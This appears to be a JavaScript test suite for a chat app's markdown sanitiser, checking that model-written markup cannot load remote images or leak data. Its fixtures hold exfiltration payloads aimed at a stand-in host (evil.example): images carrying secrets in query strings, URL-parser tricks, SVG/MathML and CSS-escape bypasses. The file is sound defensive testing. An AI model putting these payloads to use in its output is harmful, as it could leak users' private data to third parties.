import { describe, expect, it } from "vitest";

import { loadScripts } from "./helpers/appWindow.mjs";

function boot() {
  return loadScripts([
    "static/vendor/marked/12.0.2/marked.min.js",
    "static/vendor/dompurify/3.5.2/dist/purify.min.js",
    "static/js/markdown-stream.js",
  ]);
}

function render(markdown) {
  const { window, document } = boot();
  const output = document.createElement("div");
  window.injectMarkdown(output, markdown, []);
  return output;
}

describe("untrusted model markup cannot load remote resources on render", () => {
  it("replaces remote markdown images with a visible note", () => {
    const output = render("Summary ![x](https://evil.example/p?d=secret) end");
    expect(output.querySelector("img")).toBeNull();
    expect(output.innerHTML).not.toContain("evil.example");
    expect(output.textContent).toContain("[Image not loaded: x]");
    // A web address is a remote image, not a file of the agent's VM.
    expect(output.querySelector(".blocked-remote-image").classList.contains("is-local-ref")).toBe(false);
  });

  // An agent that names its shared picture as an image (a file name or VM
  // path): the answer whose pictures the app shows hides this note (CSS).
  it("marks an image that names a file instead of a web address", () => {
    const output = render("![Bunny](hasen_bild.png) ![Chart](sandbox:/mnt/data/chart.png) ![Web](//cdn.example/x.png)");
    const notes = [...output.querySelectorAll(".blocked-remote-image")];
    expect(notes.map(note => note.classList.contains("is-local-ref"))).toEqual([true, true, false]);
    expect(notes.map(note => note.dataset.localPicture)).toEqual(["hasen_bild.png", undefined, undefined]);
    // In a sentence it keeps its line; alone, its line goes with it.
    expect(output.querySelector(".local-ref-line")).toBeNull();
    const alone = render("![Bunny](hasen_bild.png)\n\nHere is your bunny.");
    expect(alone.querySelector("p.local-ref-line .is-local-ref")).not.toBeNull();
    expect(alone.querySelectorAll(".local-ref-line")).toHaveLength(1);
    expect(output.querySelector("img")).toBeNull();
  });

  it("explains protected paths in saved answers without loading or matching a local picture", () => {
    const output = render([".claude/worktrees/test/photo.png", "/project/.git/photo.png", "%2Essh/photo.png",
      "docs/.AWS/photo.png", "./.codex/photo.png", ".docker/photo.png"].map(src => `![x](${src})`).join(" "));
    const notes = [...output.querySelectorAll(".blocked-remote-image")];
    expect(notes).toHaveLength(6);
    for (const note of notes) expect(note.textContent).toMatch(/consens.*protected.*attach/);
    expect(output.querySelector("img, [data-local-picture], .is-local-ref")).toBeNull();
    expect(output.innerHTML).not.toContain("photo.png");
    const local = render("![x](file:///project/.claude/photo.png) ![x](C:/project/.git/photo.png)");
    expect(local.textContent.match(/protected path/g)).toHaveLength(2);
    expect(local.innerHTML).not.toContain("photo.png");
    expect(local.querySelector("img")).toBeNull();
    const web = render("![x](https://example.org/.claude/photo.png) ![y](docs/.gitbook/example.png)");
    expect(web.textContent).toContain("[Image not loaded: x]");
    expect(web.textContent).not.toContain("protected");
    expect(web.querySelector("[data-local-picture]").dataset.localPicture).toBe("docs/.gitbook/example.png");
  });

  it("keeps relative picture names only as keys into the chat's own files", () => {
    const output = render(["./birds/my%20pelican.svg", "../other.svg", "%2e%2e/other.svg", "/tmp/file.png",
      "https://example.org/a.jpg", "//example.org/b.png", "file:///private/file.png", "pic.png?secret=1", "bad%ff.svg"]
      .map(path => `![pic](${path})`).join(" "));
    expect([...output.querySelectorAll("[data-local-picture]")].map(node => node.dataset.localPicture)).toEqual(["birds/my pelican.svg"]);
    expect(output.querySelector("img")).toBeNull();
  });

  it("strips raw HTML images, srcset, media and style blocks", () => {
    const output = render([
      '<img src="//evil.example/a">',
      '<img src="data:image/png;base64,AAAA" srcset="https://evil.example/b 2x">',
      '<video poster="https://evil.example/c"><source src="https://evil.example/d"></video>',
      '<style>p{background:url(https://evil.example/e)}</style>',
      '<span style="background-image:url(https://evil.example/f)">text</span>',
    ].join("\n\n"));
    expect(output.innerHTML).not.toContain("evil.example");
    expect(output.querySelector('img[src^="data:image/png"]')).not.toBeNull();
    expect(output.textContent).toContain("text");
  });

  it("blocks a remote image hidden behind the URL parser or in SVG and MathML", () => {
    const output = render([
      // Tab, newline and backslash: the browser reads all three as //host.
      '<img src="/&#9;/evil.example/tab">',
      '<img src="/&#10;/evil.example/newline">',
      '<img src="/\\evil.example/backslash">',
      '<svg><image href="https://evil.example/image"></image></svg>',
      '<svg><image xlink:href="https://evil.example/xlink"></image></svg>',
      '<svg><filter><feImage href="https://evil.example/feimage"></feImage></filter></svg>',
      '<math><mglyph src="https://evil.example/mglyph"></mglyph></math>',
      '<img src="/static/own.png" alt="own">',
    ].join("\n\n"));
    expect(output.innerHTML).not.toContain("evil.example");
    expect(output.querySelector('img[src="/static/own.png"]')).not.toBeNull();
  });

  // Of this site only its files: another path is an endpoint, a VM path a note.
  it("loads a picture of this site only from its files", () => {
    const output = render([
      "![icon](/api/topics/favicon?d=x.evil.example)",
      '<img src="/static/../api/topics/favicon?d=y.evil.example">',
      '<img src="/static/%2e%2e/api/topics/favicon?d=z.evil.example">',
      "![plot](/home/sprite/plot.png)",
      "![logo](/static/brand/logo.svg)",
    ].join("\n\n"));
    expect(output.innerHTML).not.toContain("evil.example");
    expect([...output.querySelectorAll("img")].map(img => img.getAttribute("src"))).toEqual(["/static/brand/logo.svg"]);
    expect(output.querySelectorAll(".blocked-remote-image.is-local-ref")).toHaveLength(4);
  });

  // DOMPurify keeps SVG's url(...) references.
  it("drops SVG paint, mask and filter references outside the answer, keeps its own", () => {
    const output = render([
      '<svg><rect fill="url(https://evil.example/fill.svg#p)" stroke="url(#own)"></rect></svg>',
      `<svg><circle mask="url('//evil.example/mask.svg#m')" filter='url( "https://evil.example/f" )'></circle></svg>`,
      '<svg><path clip-path="url(#clip)" marker-end="url(\\68 ttps://evil.example/m)"></path></svg>',
    ].join("\n\n"));
    expect(output.innerHTML).not.toContain("evil.example");
    expect(output.querySelector('rect[stroke="url(#own)"]')).not.toBeNull();
    expect(output.querySelector('path[clip-path="url(#clip)"]')).not.toBeNull();
  });

  // Presentation attributes are CSS: an escape spells url( without its
  // letters, and an image function takes a plain string.
  it("drops SVG references spelled with a CSS escape or an image function", () => {
    const output = render([
      String.raw`<svg><rect mask="\75 rl(https://evil.example/m)" fill="#0a0"></rect></svg>`,
      `<svg><circle mask='image-set("https://evil.example/i" 1x)' stroke="url(#own)"></circle></svg>`,
      `<svg><path mask='-webkit-image-set("//evil.example/w" 1x)' d="M0 0L1 1" transform="rotate(45)"></path></svg>`,
    ].join("\n\n"));
    expect(output.innerHTML).not.toContain("evil.example");
    expect(output.querySelector('rect[fill="#0a0"]')).not.toBeNull();
    expect(output.querySelector('circle[stroke="url(#own)"]')).not.toBeNull();
    expect(output.querySelector('path[transform="rotate(45)"]')).not.toBeNull();
  });

  it("blocks a remote image before its node reaches the page document", () => {
    const { window, document } = boot();
    const adopt = document.adoptNode.bind(document);
    const adopted = [];
    // An <img> starts loading once it belongs to the page, even detached.
    document.adoptNode = node => {
      adopted.push(Boolean(node.querySelector?.('img[src*="evil.example"]')));
      return adopt(node);
    };
    const output = document.createElement("div");
    window.injectMarkdown(output, '![x](https://evil.example/p?d=secret) <img src="https://evil.example/a">', []);
    expect(adopted.length).toBeGreaterThan(0);
    expect(adopted.every(remote => !remote)).toBe(true);
    expect(output.querySelector("img")).toBeNull();
  });

  // The agent places a picture it showed in its text.
  it("turns a placed picture into an empty place that loads nothing", () => {
    const output = render("Intro.\n\n![The tower at night](picture:p2)\n\nText ![x](picture:f1) on.\n\n![y](picture:bad:ref)");
    const line = output.querySelector(".md-picture-line");
    expect(line.tagName).toBe("DIV");
    expect(line.previousElementSibling.textContent).toBe("Intro.");
    expect([...line.children].map(place => [place.className, place.dataset.picture, place.childNodes.length]))
      .toEqual([["md-picture", "p2", 0]]);
    // In a sentence it keeps its paragraph.
    expect(output.querySelector('p > .md-picture[data-picture="f1"]')).not.toBeNull();
    // Anything else is an image like any other: a note, never a place.
    expect(output.querySelectorAll(".md-picture")).toHaveLength(2);
    expect(output.querySelector("img")).toBeNull();
    expect(output.textContent).not.toContain("The tower at night");
  });

  it("keeps a filled place and what it holds through the next render", () => {
    const { window, document } = boot();
    const output = document.createElement("div");
    const text = "Intro.\n\n![The tower](picture:p2)\n\nMore.";
    window.injectMarkdown(output, text, []);
    const place = output.querySelector(".md-picture");
    const figure = document.createElement("figure");
    place.append(figure);
    window.morphMarkdown(output, text + " And more.");
    expect(output.querySelector(".md-picture")).toBe(place);
    expect(place.firstChild).toBe(figure);
    // Another picture there is another place.
    window.morphMarkdown(output, text.replace("p2", "p3"));
    expect(output.querySelector(".md-picture").dataset.picture).toBe("p3");
    expect(output.querySelector(".md-picture").childNodes.length).toBe(0);
  });

  it("shows no raw image marks while a placed picture streams in", () => {
    const { window, document } = boot();
    const output = document.createElement("div");
    for (const shown of ["Intro.\n\n![The tow", "Intro.\n\n![The tower](pic", "Intro.\n\n![The tower](picture:p2"]) {
      window.renderMarkdownStream(output, shown);
      expect(output.textContent.trim()).toBe("Intro.");
    }
    // Its line is written once something else follows (a collage may go on).
    window.renderMarkdownStream(output, "Intro.\n\n![The tower](picture:p2)");
    expect(output.querySelector(".md-picture")).toBeNull();
    window.renderMarkdownStream(output, "Intro.\n\n![The tower](picture:p2)\n\nAt");
    expect(output.querySelector('.md-picture[data-picture="p2"]')).not.toBeNull();
    expect([...output.querySelectorAll("p")].map(line => line.textContent)).toEqual(["Intro.", "At"]);
  });

  // Drawn picture by picture, a collage jumped from one large picture to
  // two, then to three: its lines come at once.
  it("holds a line of pictures until it is written whole, then shows it as one", () => {
    const { window, document } = boot();
    const output = document.createElement("div");
    const steps = ["Intro.\n\n![a](picture:p1) ![b](picture:p2)", "Intro.\n\n![a](picture:p1) ![b](picture:p2) ![c](pic",
      "Intro.\n\n![a](picture:p1) ![b](picture:p2) ![c](picture:p3)\n", "Intro.\n\n![a](picture:p1) ![b](picture:p2) ![c](picture:p3)\n![d](picture:p4)\n"];
    for (const shown of steps) {
      window.renderMarkdownStream(output, shown);
      expect(output.querySelectorAll(".md-picture")).toHaveLength(0);
      expect(output.textContent.trim()).toBe("Intro.");
    }
    window.renderMarkdownStream(output, steps[3] + "\nAfter");
    expect([...output.querySelectorAll(".md-picture-line > .md-picture")].map(place => place.dataset.picture))
      .toEqual(["p1", "p2", "p3", "p4"]);
    // A picture in a sentence is no collage and does not wait.
    const inline = document.createElement("div");
    window.renderMarkdownStream(inline, "Text ![x](picture:f1) on");
    expect(inline.querySelector('p > .md-picture[data-picture="f1"]')).not.toBeNull();
  });

  it("keeps ordinary links clickable", () => {
    const output = render("[Source](https://example.org/page)");
    expect(output.querySelector("a")?.getAttribute("href")).toBe("https://example.org/page");
  });
});
